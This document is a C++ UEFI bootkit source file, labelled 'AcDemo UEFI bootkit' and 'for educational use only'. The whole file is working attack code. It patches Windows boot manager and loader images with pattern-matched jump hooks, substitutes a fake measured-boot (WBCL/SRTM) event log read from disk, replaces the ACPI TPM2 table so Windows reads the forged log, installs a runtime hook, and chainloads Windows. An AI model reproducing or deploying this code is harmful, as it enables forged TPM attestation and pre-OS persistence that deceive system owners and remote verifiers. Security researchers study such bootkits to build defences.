// Copyright VOLQUBIT Inc.
// For educational use only. Do not misuse.
// VOLQUBIT Inc. assumes no responsibility for any damages arising from the use of this code.

#include "../include/efi_min.h"
#include "../include/runtime_demo.h"
#include "../runtime/runtime_install.h"

#include <intrin.h>
#include <string.h>

extern "C" {
#pragma function(memset)
void* memset(void* dst, int value, size_t size) {
    __stosb(static_cast<unsigned char*>(dst), static_cast<unsigned char>(value), size);
    return dst;
}
#pragma function(memcpy)
void* memcpy(void* dst, const void* src, size_t size) {
    __movsb(static_cast<unsigned char*>(dst), static_cast<const unsigned char*>(src), size);
    return dst;
}
#pragma function(memcmp)
int memcmp(const void* left, const void* right, size_t size) {
    const auto* a = static_cast<const unsigned char*>(left);
    const auto* b = static_cast<const unsigned char*>(right);
    for (size_t i = 0; i < size; i++) {
        if (a[i] != b[i]) return a[i] < b[i] ? -1 : 1;
    }
    return 0;
}
}

namespace {

EFI_SYSTEM_TABLE* gST;
EFI_PHYSICAL_ADDRESS gHostLogAddress = 0;
UINTN gHostLogSize = 0;

using ImageLoadFunction = EFI_STATUS (*)(
    BOOLEAN, EFI_HANDLE, void*, void*, UINTN, EFI_HANDLE*);
using ImageStartFunction = EFI_STATUS (*)(EFI_HANDLE, UINTN*, CHAR16**);
using BlSiPackageLog2Function = EFI_STATUS (*)(
    const EFI_GUID*, const void*, UINT32, UINT8, UINT8);
using SipPackageWbclLogFunction = EFI_STATUS (*)(
    void*, const EFI_GUID*, UINT8, UINT8);
using ImgFwStartBootApplicationFunction = EFI_STATUS (*)(
    void*, void*, UINT32, void*, void*);
using BlImgStartBootApplicationFunction = EFI_STATUS (*)(
    UINT32, void*, void*);

struct SipPackageHookState {
    BlSiPackageLog2Function packageLog;
    SipPackageWbclLogFunction original;
};

ImageLoadFunction gOriginalLoadImage = nullptr;
ImageStartFunction gOriginalStartImage = nullptr;
SipPackageHookState gBootManagerSipHook{};
SipPackageHookState gLoaderSipHook{};
ImgFwStartBootApplicationFunction gImgFwStartBootApplication = nullptr;
BlImgStartBootApplicationFunction gOriginalBlImgStartBootApplication = nullptr;
void*** gBootApplicationArraySlot = nullptr;
UINT32* gBootApplicationCount = nullptr;

void Print(const CHAR16* s) { gST->ConOut->OutputString(gST->ConOut, s); }

void PrintHex(uint64_t v) {
    CHAR16 buf[19] = L"0x";
    for (int i = 0; i < 16; i++) {
        const int nibble = (v >> ((15 - i) * 4)) & 0xF;
        buf[2 + i] = static_cast<CHAR16>(nibble < 10 ? L'0' + nibble : L'A' + nibble - 10);
    }
    buf[18] = 0;
    Print(buf);
}

void PrintDec(uint64_t v) {
    CHAR16 buf[21];
    int i = 20;
    buf[i] = 0;
    do {
        buf[--i] = static_cast<CHAR16>(L'0' + v % 10);
        v /= 10;
    } while (v);
    Print(buf + i);
}

UINTN StrLen(const CHAR16* s) {
    UINTN n = 0;
    while (s[n]) n++;
    return n;
}

UINTN DevicePathSize(const EFI_DEVICE_PATH_PROTOCOL* dp) {
    const auto start = reinterpret_cast<const uint8_t*>(dp);
    auto p = start;
    for (;;) {
        auto node = reinterpret_cast<const EFI_DEVICE_PATH_PROTOCOL*>(p);
        if (node->Type == END_DEVICE_PATH_TYPE && node->SubType == END_ENTIRE_DEVICE_PATH) break;
        p += node->Length[0] | (node->Length[1] << 8);
    }
    return static_cast<UINTN>(p - start);
}

bool GuidEquals(const EFI_GUID* left, const EFI_GUID* right) {
    return memcmp(left, right, sizeof(EFI_GUID)) == 0;
}

bool SignatureEquals(const EFI_ACPI_DESCRIPTION_HEADER* header, const char sig[4]) {
    return memcmp(&header->Signature, sig, 4) == 0;
}

template <typename T>
T ReadUnaligned(const uint8_t* address) {
    T value{};
    memcpy(&value, address, sizeof(value));
    return value;
}

template <typename T>
void WriteUnaligned(uint8_t* address, T value) {
    memcpy(address, &value, sizeof(value));
}

constexpr UINT8 kSipPackageBootManager[] = {
    0x4C, 0x8B, 0xDC, 0x49, 0x89, 0x5B, 0x08, 0x49, 0x89, 0x6B, 0x10, 0x49,
    0x89, 0x73, 0x18, 0x57, 0x41, 0x56, 0x41, 0x57, 0x48, 0x83, 0xEC, 0x40,
    0x48, 0x8B, 0x1D, 0x2D, 0x63, 0x14, 0x00, 0x49};
constexpr UINT8 kSipPackageBootManagerLegacy[] = {
    0x4C, 0x8B, 0xDC, 0x49, 0x89, 0x5B, 0x08, 0x49, 0x89, 0x6B, 0x10, 0x49,
    0x89, 0x73, 0x18, 0x57, 0x41, 0x56, 0x41, 0x57, 0x48, 0x83, 0xEC, 0x40,
    0x48, 0x8B, 0x1D, 0x59, 0x63, 0x14, 0x00, 0x49};
constexpr UINT8 kSipPackageLoader[] = {
    0x4C, 0x8B, 0xDC, 0x49, 0x89, 0x5B, 0x08, 0x49, 0x89, 0x6B, 0x10, 0x49,
    0x89, 0x73, 0x18, 0x57, 0x41, 0x56, 0x41, 0x57, 0x48, 0x83, 0xEC, 0x40,
    0x48, 0x8B, 0x1D, 0x5D, 0x55, 0x19, 0x00, 0x49};
constexpr UINT8 kBlSiPackageBootManager[] = {
    0x48, 0x89, 0x5C, 0x24, 0x08, 0x48, 0x89, 0x6C, 0x24, 0x10, 0x48, 0x89,
    0x74, 0x24, 0x18, 0x57, 0x41, 0x54, 0x41, 0x55, 0x41, 0x56, 0x41, 0x57,
    0x48, 0x83, 0xEC, 0x30, 0x33, 0xDB, 0x41, 0x8B};
constexpr UINT8 kBlSiPackageLoader[] = {
    0x48, 0x8B, 0xC4, 0x48, 0x89, 0x58, 0x08, 0x48, 0x89, 0x68, 0x10, 0x48,
    0x89, 0x70, 0x18, 0x48, 0x89, 0x78, 0x20, 0x41, 0x54, 0x41, 0x56, 0x41,
    0x57, 0x48, 0x83, 0xEC, 0x30, 0x33, 0xDB, 0x41};
constexpr UINT8 kBlImgStartBootApplication[] = {
    0x48, 0x8B, 0xC4, 0x48, 0x89, 0x58, 0x08, 0x48, 0x89, 0x70, 0x10, 0x48,
    0x89, 0x78, 0x18, 0x55, 0x41, 0x54, 0x41, 0x56, 0x48, 0x8D, 0x68, 0xA1,
    0x48, 0x81, 0xEC, 0xC0, 0x00, 0x00, 0x00, 0x8B};

inline constexpr EFI_GUID kWbclGuid = {
    0xB639D9DD, 0x6272, 0x471C,
    {0xB1, 0xB2, 0x59, 0x34, 0x10, 0x48, 0xE0, 0x2F}};

UINT8* FindPatternInExecutableImage(
    UINT8* image, UINTN imageSize, const UINT8* pattern, UINTN patternSize) {
    if (image[0] != 'M' || image[1] != 'Z') return nullptr;
    const UINT32 peOffset = ReadUnaligned<UINT32>(image + 0x3C);
    if (static_cast<UINTN>(peOffset) + 24 > imageSize ||
        memcmp(image + peOffset, "PE\0\0", 4) != 0) {
        return nullptr;
    }
    auto* coff = image + peOffset + 4;
    const UINT16 sectionCount = ReadUnaligned<UINT16>(coff + 2);
    const UINT16 optionalSize = ReadUnaligned<UINT16>(coff + 16);
    auto* optional = coff + 20;
    if (optionalSize < 2 || ReadUnaligned<UINT16>(optional) != 0x20B) {
        return nullptr;
    }
    auto* sections = optional + optionalSize;
    if (reinterpret_cast<UINTN>(sections) + sectionCount * 40 >
        reinterpret_cast<UINTN>(image) + imageSize) {
        return nullptr;
    }

    for (UINT16 i = 0; i < sectionCount; i++) {
        auto* section = sections + i * 40;
        const UINT32 characteristics = ReadUnaligned<UINT32>(section + 36);
        if ((characteristics & 0x20000000u) == 0) continue;
        const UINT32 virtualSize = ReadUnaligned<UINT32>(section + 8);
        const UINT32 virtualAddress = ReadUnaligned<UINT32>(section + 12);
        const UINT32 rawSize = ReadUnaligned<UINT32>(section + 16);
        const UINTN scanSize = virtualSize != 0 ? virtualSize : rawSize;
        if (static_cast<UINTN>(virtualAddress) + scanSize > imageSize ||
            patternSize > scanSize) {
            continue;
        }
        auto* code = image + virtualAddress;
        for (UINTN offset = 0; offset + patternSize <= scanSize; offset++) {
            if (memcmp(code + offset, pattern, patternSize) == 0) {
                return code + offset;
            }
        }
    }
    return nullptr;
}

void WriteAbsoluteJump(UINT8* where, const void* target) {
    where[0] = 0x48;
    where[1] = 0xB8;
    const uint64_t address = reinterpret_cast<uint64_t>(target);
    memcpy(where + 2, &address, sizeof(address));
    where[10] = 0xFF;
    where[11] = 0xE0;
}

bool InstallJumpTrampoline(UINT8* function, const void* hook,
                           void** originalOut) {
    constexpr UINTN kStolenBytes = 15;
    EFI_PHYSICAL_ADDRESS trampolineAddress = 0;
    EFI_STATUS status = gST->BootServices->AllocatePages(
        AllocateAnyPages, EfiLoaderCode, 1, &trampolineAddress);
    if (EFI_ERROR(status)) return false;

    auto* trampoline = reinterpret_cast<UINT8*>(
        static_cast<UINTN>(trampolineAddress));
    memcpy(trampoline, function, kStolenBytes);
    WriteAbsoluteJump(trampoline + kStolenBytes, function + kStolenBytes);
    if (originalOut) *originalOut = trampoline;
    WriteAbsoluteJump(function, hook);
    function[12] = 0x90;
    function[13] = 0x90;
    function[14] = 0x90;
    return true;
}

bool PatchSipPackageFunction(UINT8* function, UINT8* packageLog2,
                             SipPackageWbclLogFunction hook,
                             SipPackageHookState* state) {
    void* original = nullptr;
    if (!InstallJumpTrampoline(
            function, reinterpret_cast<const void*>(hook), &original)) {
        return false;
    }
    state->packageLog = reinterpret_cast<BlSiPackageLog2Function>(packageLog2);
    state->original = reinterpret_cast<SipPackageWbclLogFunction>(original);
    return true;
}

EFI_STATUS HookSipPackageWbclLog(
    SipPackageHookState* state, void* key, const EFI_GUID* guid,
    UINT8 includeHeader, UINT8 flag2) {
    if (guid && GuidEquals(guid, &kWbclGuid)) {
        if (!state->packageLog || gHostLogAddress == 0) return EFI_NOT_FOUND;
        return state->packageLog(
            guid,
            reinterpret_cast<const void*>(static_cast<UINTN>(gHostLogAddress)),
            static_cast<UINT32>(gHostLogSize), includeHeader, flag2);
    }
    if (state->original) {
        return state->original(key, guid, includeHeader, flag2);
    }
    return EFI_SUCCESS;
}

EFI_STATUS HookSipPackageBootManager(void* key, const EFI_GUID* guid,
                                     UINT8 includeHeader, UINT8 flag2) {
    return HookSipPackageWbclLog(
        &gBootManagerSipHook, key, guid, includeHeader, flag2);
}

EFI_STATUS HookSipPackageLoader(void* key, const EFI_GUID* guid,
                                UINT8 includeHeader, UINT8 flag2) {
    return HookSipPackageWbclLog(
        &gLoaderSipHook, key, guid, includeHeader, flag2);
}

UINTN PatchRawWindowsImage(UINT8* image, UINTN imageSize);

EFI_STATUS HookImgFwStartBootApplication(void* context, void* imageBase,
                                         UINT32 imageSize, void* arg4,
                                         void* bootApplicationParameters) {
    if (imageBase && imageSize >= 0x1000) {
        PatchRawWindowsImage(
            static_cast<UINT8*>(imageBase), static_cast<UINTN>(imageSize));
    }
    if (!gImgFwStartBootApplication) return EFI_NOT_FOUND;
    return gImgFwStartBootApplication(
        context, imageBase, imageSize, arg4, bootApplicationParameters);
}

EFI_STATUS HookBlImgStartBootApplication(UINT32 index, void* arg2, void* arg3) {
    if (gBootApplicationArraySlot && gBootApplicationCount &&
        index < *gBootApplicationCount) {
        void** array = *gBootApplicationArraySlot;
        if (array && array[index]) {
            auto* bootApplication = static_cast<UINT8*>(array[index]);
            auto* functionSlot = reinterpret_cast<void**>(bootApplication);
            if (*functionSlot &&
                *functionSlot != reinterpret_cast<void*>(
                    HookImgFwStartBootApplication)) {
                if (!gImgFwStartBootApplication) {
                    gImgFwStartBootApplication =
                        reinterpret_cast<ImgFwStartBootApplicationFunction>(
                            *functionSlot);
                }
                *functionSlot = reinterpret_cast<void*>(
                    HookImgFwStartBootApplication);
            }
        }
    }
    if (!gOriginalBlImgStartBootApplication) return EFI_NOT_FOUND;
    return gOriginalBlImgStartBootApplication(index, arg2, arg3);
}

UINTN PatchRawWindowsImage(UINT8* image, UINTN imageSize) {
    if (!image || imageSize < 0x1000) return 0;
    UINTN patched = 0;

    UINT8* bootSip = FindPatternInExecutableImage(
        image, imageSize, kSipPackageBootManager,
        sizeof(kSipPackageBootManager));
    if (!bootSip) {
        bootSip = FindPatternInExecutableImage(
            image, imageSize, kSipPackageBootManagerLegacy,
            sizeof(kSipPackageBootManagerLegacy));
    }
    UINT8* bootBlSi = FindPatternInExecutableImage(
        image, imageSize, kBlSiPackageBootManager,
        sizeof(kBlSiPackageBootManager));
    if (bootSip && bootBlSi &&
        PatchSipPackageFunction(
            bootSip, bootBlSi, HookSipPackageBootManager,
            &gBootManagerSipHook)) {
        patched++;
    }

    UINT8* loaderSip = FindPatternInExecutableImage(
        image, imageSize, kSipPackageLoader, sizeof(kSipPackageLoader));
    UINT8* loaderBlSi = FindPatternInExecutableImage(
        image, imageSize, kBlSiPackageLoader, sizeof(kBlSiPackageLoader));
    if (loaderSip && loaderBlSi &&
        PatchSipPackageFunction(
            loaderSip, loaderBlSi, HookSipPackageLoader,
            &gLoaderSipHook)) {
        patched++;
    }

    UINT8* startBoot = FindPatternInExecutableImage(
        image, imageSize, kBlImgStartBootApplication,
        sizeof(kBlImgStartBootApplication));
    if (startBoot && !gOriginalBlImgStartBootApplication) {
        for (UINTN offset = 0; offset + 16 <= 0x200; offset++) {
            if (memcmp(startBoot + offset, "\x0F\xAE\xE8\x48\x8B\x05", 6) != 0 ||
                memcmp(startBoot + offset + 10, "\x48\x8B\x3C\xD8", 4) != 0) {
                continue;
            }
            const int32_t displacement =
                ReadUnaligned<int32_t>(startBoot + offset + 6);
            auto* globalAddress = startBoot + offset + 10 + displacement;
            gBootApplicationArraySlot =
                reinterpret_cast<void***>(globalAddress);
            gBootApplicationCount =
                reinterpret_cast<UINT32*>(globalAddress - 4);
            void* original = nullptr;
            if (InstallJumpTrampoline(
                    startBoot,
                    reinterpret_cast<const void*>(
                        HookBlImgStartBootApplication),
                    &original)) {
                gOriginalBlImgStartBootApplication =
                    reinterpret_cast<BlImgStartBootApplicationFunction>(
                        original);
                patched++;
            }
            break;
        }
    }

    if (patched != 0) {
        int cpuInfo[4];
        __cpuid(cpuInfo, 0);
        Print(L"  patched Windows WBCL persistence: ");
        PrintDec(patched);
        Print(L"\r\n");
    }
    return patched;
}

UINTN PatchWindowsImage(EFI_HANDLE imageHandle) {
    if (!imageHandle) return 0;
    EFI_LOADED_IMAGE_PROTOCOL* loaded = nullptr;
    if (EFI_ERROR(gST->BootServices->HandleProtocol(
            imageHandle, &EFI_LOADED_IMAGE_PROTOCOL_GUID,
            reinterpret_cast<void**>(&loaded))) ||
        !loaded || !loaded->ImageBase || loaded->ImageSize < 0x1000) {
        return 0;
    }
    return PatchRawWindowsImage(
        static_cast<UINT8*>(loaded->ImageBase),
        static_cast<UINTN>(loaded->ImageSize));
}

EFI_STATUS HookLoadImage(BOOLEAN bootPolicy, EFI_HANDLE parentImage,
                         void* devicePath, void* sourceBuffer,
                         UINTN sourceSize, EFI_HANDLE* imageHandle) {
    EFI_STATUS status = gOriginalLoadImage(
        bootPolicy, parentImage, devicePath, sourceBuffer, sourceSize,
        imageHandle);
    if (!EFI_ERROR(status) && imageHandle) {
        PatchWindowsImage(*imageHandle);
    }
    return status;
}

EFI_STATUS HookStartImage(EFI_HANDLE imageHandle, UINTN* exitDataSize,
                          CHAR16** exitData) {
    PatchWindowsImage(imageHandle);
    return gOriginalStartImage(imageHandle, exitDataSize, exitData);
}

void HookWindowsImageLoading() {
    EFI_BOOT_SERVICES* bs = gST->BootServices;
    if (!gOriginalLoadImage) gOriginalLoadImage = bs->LoadImage;
    if (!gOriginalStartImage) gOriginalStartImage = bs->StartImage;
    bs->LoadImage = HookLoadImage;
    bs->StartImage = HookStartImage;
}

EFI_STATUS ReadHostLog(EFI_HANDLE deviceHandle, void** outBuffer, UINTN* outSize) {
    EFI_BOOT_SERVICES* bs = gST->BootServices;
    EFI_SIMPLE_FILE_SYSTEM_PROTOCOL* fs = nullptr;
    EFI_STATUS status = bs->HandleProtocol(
        deviceHandle, &EFI_SIMPLE_FILE_SYSTEM_PROTOCOL_GUID,
        reinterpret_cast<void**>(&fs));
    if (EFI_ERROR(status) || !fs) return status;

    EFI_FILE_PROTOCOL* root = nullptr;
    status = fs->OpenVolume(fs, &root);
    if (EFI_ERROR(status) || !root) return status;

    EFI_FILE_PROTOCOL* file = nullptr;
    status = root->Open(root, &file, L"\\EFI\\acdemo\\host-srtm.bin",
                        EFI_FILE_MODE_READ, 0);
    if (EFI_ERROR(status) || !file) {
        root->Close(root);
        return status;
    }

    constexpr UINTN kMaxLogSize = 1024 * 1024;
    void* buffer = nullptr;
    status = bs->AllocatePool(EfiLoaderData, kMaxLogSize, &buffer);
    if (EFI_ERROR(status) || !buffer) {
        file->Close(file);
        root->Close(root);
        return status;
    }

    UINTN total = 0;
    for (;;) {
        UINTN chunk = kMaxLogSize - total;
        if (chunk == 0) {
            status = EFI_OUT_OF_RESOURCES;
            break;
        }
        status = file->Read(file, &chunk,
                            static_cast<uint8_t*>(buffer) + total);
        if (EFI_ERROR(status)) break;
        if (chunk == 0) break;
        total += chunk;
    }
    file->Close(file);
    root->Close(root);
    if (EFI_ERROR(status) || total == 0) {
        bs->FreePool(buffer);
        return EFI_ERROR(status) ? status : EFI_NOT_FOUND;
    }
    *outBuffer = buffer;
    *outSize = total;
    return EFI_SUCCESS;
}

const EFI_ACPI_RSDP* FindRsdp() {
    auto entries = reinterpret_cast<const EFI_CONFIGURATION_TABLE*>(
        gST->ConfigurationTable);
    const EFI_ACPI_RSDP* best = nullptr;
    for (UINTN i = 0; i < gST->NumberOfTableEntries; i++) {
        if (!GuidEquals(&entries[i].VendorGuid, &EFI_ACPI_20_TABLE_GUID) &&
            !GuidEquals(&entries[i].VendorGuid, &EFI_ACPI_10_TABLE_GUID)) {
            continue;
        }
        const auto* rsdp = static_cast<const EFI_ACPI_RSDP*>(entries[i].VendorTable);
        if (!rsdp || memcmp(rsdp->Signature, "RSD PTR ", 8) != 0) continue;
        if (!best || rsdp->Revision > best->Revision) best = rsdp;
    }
    return best;
}

bool ValidAcpiList(const EFI_ACPI_DESCRIPTION_HEADER* table,
                   const char signature[4], UINTN entrySize) {
    if (!table || !SignatureEquals(table, signature) ||
        table->Length < sizeof(EFI_ACPI_DESCRIPTION_HEADER) ||
        table->Length > 16 * 1024 * 1024) {
        return false;
    }
    return ((table->Length - sizeof(EFI_ACPI_DESCRIPTION_HEADER)) % entrySize) == 0;
}

EFI_ACPI_DESCRIPTION_HEADER* FindTpm2InList(
    EFI_ACPI_DESCRIPTION_HEADER* list, bool entriesAre64Bit) {
    const UINTN entrySize = entriesAre64Bit ? 8 : 4;
    const char* signature = entriesAre64Bit ? "XSDT" : "RSDT";
    if (!ValidAcpiList(list, signature, entrySize)) return nullptr;

    auto* bytes = reinterpret_cast<uint8_t*>(list);
    const UINTN count =
        (list->Length - sizeof(EFI_ACPI_DESCRIPTION_HEADER)) / entrySize;
    for (UINTN i = 0; i < count; i++) {
        const uint8_t* entry =
            bytes + sizeof(EFI_ACPI_DESCRIPTION_HEADER) + i * entrySize;
        const UINTN address = entriesAre64Bit
            ? static_cast<UINTN>(ReadUnaligned<uint64_t>(entry))
            : static_cast<UINTN>(ReadUnaligned<uint32_t>(entry));
        auto* table = reinterpret_cast<EFI_ACPI_DESCRIPTION_HEADER*>(address);
        if (table && SignatureEquals(table, "TPM2")) return table;
    }
    return nullptr;
}

void RecomputeAcpiChecksum(EFI_ACPI_DESCRIPTION_HEADER* table) {
    auto* bytes = reinterpret_cast<uint8_t*>(table);
    bytes[9] = 0;
    uint8_t sum = 0;
    for (UINT32 i = 0; i < table->Length; i++) {
        sum = static_cast<uint8_t>(sum + bytes[i]);
    }
    bytes[9] = static_cast<uint8_t>(0 - sum);
}

bool ReplaceTableReference(EFI_ACPI_DESCRIPTION_HEADER* list,
                           bool entriesAre64Bit,
                           EFI_ACPI_DESCRIPTION_HEADER* oldTable,
                           EFI_PHYSICAL_ADDRESS newAddress) {
    const UINTN entrySize = entriesAre64Bit ? 8 : 4;
    const char* signature = entriesAre64Bit ? "XSDT" : "RSDT";
    if (!ValidAcpiList(list, signature, entrySize)) return false;

    auto* bytes = reinterpret_cast<uint8_t*>(list);
    const UINTN count =
        (list->Length - sizeof(EFI_ACPI_DESCRIPTION_HEADER)) / entrySize;
    bool changed = false;
    for (UINTN i = 0; i < count; i++) {
        uint8_t* entry =
            bytes + sizeof(EFI_ACPI_DESCRIPTION_HEADER) + i * entrySize;
        const UINTN address = entriesAre64Bit
            ? static_cast<UINTN>(ReadUnaligned<uint64_t>(entry))
            : static_cast<UINTN>(ReadUnaligned<uint32_t>(entry));
        if (reinterpret_cast<EFI_ACPI_DESCRIPTION_HEADER*>(address) != oldTable) {
            continue;
        }
        if (entriesAre64Bit) {
            WriteUnaligned<uint64_t>(entry, static_cast<uint64_t>(newAddress));
        } else {
            if (newAddress > 0xFFFFFFFFull) return false;
            WriteUnaligned<uint32_t>(entry, static_cast<uint32_t>(newAddress));
        }
        changed = true;
    }
    if (changed) RecomputeAcpiChecksum(list);
    return changed;
}

EFI_STATUS ReplaceTpm2Table(EFI_PHYSICAL_ADDRESS logAddress, UINTN logSize) {
    Print(L"  locating ACPI RSDP...\r\n");
    const EFI_ACPI_RSDP* rsdp = FindRsdp();
    if (!rsdp) return EFI_NOT_FOUND;
    Print(L"  RSDP                     : ");
    PrintHex(reinterpret_cast<uint64_t>(rsdp));
    Print(L" rev=");
    PrintDec(rsdp->Revision);
    Print(L"\r\n");

    auto* xsdt = rsdp->Revision >= 2 && rsdp->XsdtAddress != 0
        ? reinterpret_cast<EFI_ACPI_DESCRIPTION_HEADER*>(
              static_cast<UINTN>(rsdp->XsdtAddress))
        : nullptr;
    auto* rsdt = reinterpret_cast<EFI_ACPI_DESCRIPTION_HEADER*>(
        static_cast<UINTN>(rsdp->RsdtAddress));
    Print(L"  XSDT / RSDT              : ");
    PrintHex(reinterpret_cast<uint64_t>(xsdt));
    Print(L" / ");
    PrintHex(reinterpret_cast<uint64_t>(rsdt));
    Print(L"\r\n");

    EFI_ACPI_DESCRIPTION_HEADER* oldTable =
        FindTpm2InList(xsdt, true);
    if (!oldTable) oldTable = FindTpm2InList(rsdt, false);
    if (!oldTable) return EFI_NOT_FOUND;
    Print(L"  old TPM2 table found     : ");
    PrintHex(reinterpret_cast<uint64_t>(oldTable));
    Print(L"\r\n");

    UINT32 lamlOffset = 0;
    UINT32 lasaOffset = 0;
    UINT32 replacementLength = 0;
    if (oldTable->Revision == 4) {
        lamlOffset = 64;
        lasaOffset = 68;
        replacementLength = 76;
    } else if (oldTable->Revision == 5) {
        lamlOffset = 68;
        lasaOffset = 72;
        replacementLength = 80;
    } else {
        Print(L"  TPM2 ACPI rev unsupported : ");
        PrintDec(oldTable->Revision);
        Print(L"\r\n");
        return EFI_UNSUPPORTED;
    }
    if (oldTable->Length < 52) return EFI_INVALID_PARAMETER;

    EFI_PHYSICAL_ADDRESS replacementAddress = 0;
    Print(L"  allocating replacement...\r\n");
    EFI_STATUS status = gST->BootServices->AllocatePages(
        AllocateAnyPages, EfiRuntimeServicesData, 1, &replacementAddress);
    if (EFI_ERROR(status)) return status;
    Print(L"  replacement allocated    : ");
    PrintHex(replacementAddress);
    Print(L"\r\n");

    auto* replacement = reinterpret_cast<uint8_t*>(
        static_cast<UINTN>(replacementAddress));
    memset(replacement, 0, 4096);
    const UINT32 copyLength =
        oldTable->Length < replacementLength ? oldTable->Length : replacementLength;
    memcpy(replacement, oldTable, copyLength);

    auto* replacementHeader =
        reinterpret_cast<EFI_ACPI_DESCRIPTION_HEADER*>(replacement);
    replacementHeader->Length = replacementLength;
    WriteUnaligned<uint32_t>(replacement + lamlOffset,
                             static_cast<uint32_t>(logSize));
    WriteUnaligned<uint64_t>(replacement + lasaOffset, logAddress);
    RecomputeAcpiChecksum(replacementHeader);
    Print(L"  replacement checksummed\r\n");

    Print(L"  updating XSDT reference...\r\n");
    bool replaced = ReplaceTableReference(
        xsdt, true, oldTable, replacementAddress);
    Print(L"  updating RSDT reference...\r\n");
    replaced |= ReplaceTableReference(
        rsdt, false, oldTable, replacementAddress);
    if (!replaced) {
        Print(L"  TPM2 ACPI reference update failed\r\n");
        return EFI_NOT_FOUND;
    }

    Print(L"  old TPM2 ACPI table      : ");
    PrintHex(reinterpret_cast<uint64_t>(oldTable));
    Print(L" rev=");
    PrintDec(oldTable->Revision);
    Print(L" len=");
    PrintDec(oldTable->Length);
    Print(L"\r\n");
    Print(L"  replacement TPM2 table   : ");
    PrintHex(replacementAddress);
    Print(L" len=");
    PrintDec(replacementLength);
    Print(L"\r\n");
    Print(L"  new LAML/LASA            : ");
    PrintDec(logSize);
    Print(L" / ");
    PrintHex(logAddress);
    Print(L"\r\n");
    return EFI_SUCCESS;
}

EFI_STATUS ChainloadWindows(EFI_HANDLE imageHandle,
                            const EFI_LOADED_IMAGE_PROTOCOL* self) {
    EFI_BOOT_SERVICES* bs = gST->BootServices;
    EFI_DEVICE_PATH_PROTOCOL* deviceDp = nullptr;
    EFI_STATUS status = bs->HandleProtocol(
        self->DeviceHandle, &EFI_DEVICE_PATH_PROTOCOL_GUID,
        reinterpret_cast<void**>(&deviceDp));
    if (EFI_ERROR(status)) return status;

    static const CHAR16 kPath[] = L"\\EFI\\Microsoft\\Boot\\bootmgfw.efi";
    const UINTN prefix = DevicePathSize(deviceDp);
    const UINTN fileNode =
        sizeof(EFI_DEVICE_PATH_PROTOCOL) + (StrLen(kPath) + 1) * sizeof(CHAR16);
    uint8_t* dp = nullptr;
    status = bs->AllocatePool(
        EfiLoaderData, prefix + fileNode + sizeof(EFI_DEVICE_PATH_PROTOCOL),
        reinterpret_cast<void**>(&dp));
    if (EFI_ERROR(status)) return status;

    memcpy(dp, deviceDp, prefix);
    auto* file = reinterpret_cast<EFI_DEVICE_PATH_PROTOCOL*>(dp + prefix);
    file->Type = MEDIA_DEVICE_PATH;
    file->SubType = MEDIA_FILEPATH_DP;
    file->Length[0] = static_cast<uint8_t>(fileNode & 0xFF);
    file->Length[1] = static_cast<uint8_t>(fileNode >> 8);
    memcpy(file + 1, kPath, sizeof(kPath));
    auto* end = reinterpret_cast<EFI_DEVICE_PATH_PROTOCOL*>(
        dp + prefix + fileNode);
    end->Type = END_DEVICE_PATH_TYPE;
    end->SubType = END_ENTIRE_DEVICE_PATH;
    end->Length[0] = sizeof(EFI_DEVICE_PATH_PROTOCOL);
    end->Length[1] = 0;

    EFI_HANDLE windows = nullptr;
    status = bs->LoadImage(0, imageHandle, dp, nullptr, 0, &windows);
    bs->FreePool(dp);
    if (EFI_ERROR(status)) return status;
    Print(L"  chainloading             : \\EFI\\Microsoft\\Boot\\bootmgfw.efi\r\n");
    bs->Stall(3 * 1000 * 1000);
    return bs->StartImage(windows, nullptr, nullptr);
}

}

extern "C" EFI_STATUS EfiMain(EFI_HANDLE imageHandle,
                              EFI_SYSTEM_TABLE* systemTable) {
    gST = systemTable;
    gST->ConOut->ClearScreen(gST->ConOut);
    Print(L"=== AcDemo UEFI bootkit (ACPI TPM2 event-log replacement) ===\r\n");

    EFI_LOADED_IMAGE_PROTOCOL* self = nullptr;
    EFI_STATUS status = gST->BootServices->HandleProtocol(
        imageHandle, &EFI_LOADED_IMAGE_PROTOCOL_GUID,
        reinterpret_cast<void**>(&self));
    if (EFI_ERROR(status) || !self) {
        Print(L"  cannot locate loaded image\r\n");
        return status;
    }

    void* hostLog = nullptr;
    UINTN hostLogSize = 0;
    status = ReadHostLog(self->DeviceHandle, &hostLog, &hostLogSize);
    if (EFI_ERROR(status)) {
        Print(L"  cannot read \\EFI\\acdemo\\host-srtm.bin: ");
        PrintHex(status);
        Print(L"\r\n");
        gST->BootServices->Stall(5 * 1000 * 1000);
        return status;
    }
    Print(L"  host SRTM log            : ");
    PrintDec(hostLogSize);
    Print(L" bytes\r\n");

    const UINTN pages = (hostLogSize + 4095) / 4096;
    EFI_PHYSICAL_ADDRESS runtimeLog = 0;
    status = gST->BootServices->AllocatePages(
        AllocateAnyPages, EfiRuntimeServicesData, pages, &runtimeLog);
    if (EFI_ERROR(status)) {
        Print(L"  cannot allocate runtime log pages: ");
        PrintHex(status);
        Print(L"\r\n");
        return status;
    }
    memcpy(reinterpret_cast<void*>(static_cast<UINTN>(runtimeLog)),
           hostLog, hostLogSize);
    if (pages * 4096 > hostLogSize) {
        memset(reinterpret_cast<uint8_t*>(static_cast<UINTN>(runtimeLog)) +
                   hostLogSize,
               0, pages * 4096 - hostLogSize);
    }
    gST->BootServices->FreePool(hostLog);

    gHostLogAddress = runtimeLog;
    gHostLogSize = hostLogSize;

    status = ReplaceTpm2Table(runtimeLog, hostLogSize);
    if (EFI_ERROR(status)) {
        Print(L"  TPM2 table patch failed  : ");
        PrintHex(status);
        Print(L"\r\n");
        gST->BootServices->Stall(5 * 1000 * 1000);
        return status;
    }
    Print(L"  TPM2 ACPI table patched (TBS will read the replacement log)\r\n\r\n");

    HookWindowsImageLoading();
    Print(L"  Windows image hooks installed\r\n");

    AcDemoRuntimeHookInfo runtimeHook{};
    status = AcDemoInstallRuntimeHook(gST, &runtimeHook);
    if (EFI_ERROR(status)) {
        Print(L"  runtime hook failed      : ");
        PrintHex(status);
        Print(L"\r\n");
        gST->BootServices->Stall(5 * 1000 * 1000);
        return status;
    }
    Print(L"  runtime hook             : installed\r\n");
    Print(L"    hook code              : ");
    PrintHex(runtimeHook.CodePage);
    Print(L" (");
    PrintDec(runtimeHook.BlobSize);
    Print(L" bytes)\r\n");
    Print(L"    state                  : ");
    PrintHex(runtimeHook.StatePage);
    Print(L"\r\n");
    Print(L"    demo GUID              : ");
    Print(ACDEMO_RUNTIME_GUID_STR);
    Print(L"\r\n");

    status = ChainloadWindows(imageHandle, self);
    Print(L"  chainload failed         : ");
    PrintHex(status);
    Print(L"\r\n");
